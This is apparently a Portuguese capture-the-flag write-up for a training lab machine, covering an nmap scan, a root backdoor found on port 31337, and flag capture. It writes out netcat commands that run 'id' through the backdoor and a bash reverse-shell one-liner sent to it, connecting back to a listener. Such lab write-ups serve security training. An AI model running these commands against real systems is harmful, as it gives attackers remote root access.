# Maq141 - FTP e IRC Server — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.141` (`MEOWTH`)
- **Data:** 11/02/2026 *(última edição no Notion)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sV 192.168.10.141 -T5
```

```text
PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 2.3.4
22/tcp    open  ssh     OpenSSH 5.8 (protocol 2.0)
23/tcp    open  telnet  Linux telnetd
6667/tcp  open  irc     ircu ircd
31337/tcp open  Elite?
SF-Port31337-TCP: "/bin/bash: line 1: GET: command not found\n"
Service Info: Host: MEOWTH.localdomain; OSs: Unix, Linux
```

## 2. Exploração (Backdoor `root` na porta 31337)

A resposta do `nmap` na porta `31337` retornou um erro de `/bin/bash`, indicando que qualquer entrada enviada era interpretada diretamente por uma shell do sistema.

Testei com `netcat`:

```bash
echo "id" | nc -vn 192.168.10.141 31337
# uid=0(root) gid=0(root) groups=0(root)
```

Como o serviço aceitava apenas uma conexão antes de fechar/ficar instável, reiniciei a máquina pelo painel do laboratório e disparei uma *reverse shell* em uma única tentativa (*one-shot*):

```bash
# Terminal 1 (alvo):
echo "bash -i >& /dev/tcp/192.168.100.3/4444 0>&1" | nc -vn 192.168.10.141 31337

# Terminal 2 (listener):
nc -lvp 4444
```

## 3. Captura da Flag

Confirmado `whoami` como `root`, fui até `/root` e capturei a flag:

- **Flag:** `<FLAG_REDACTED>`
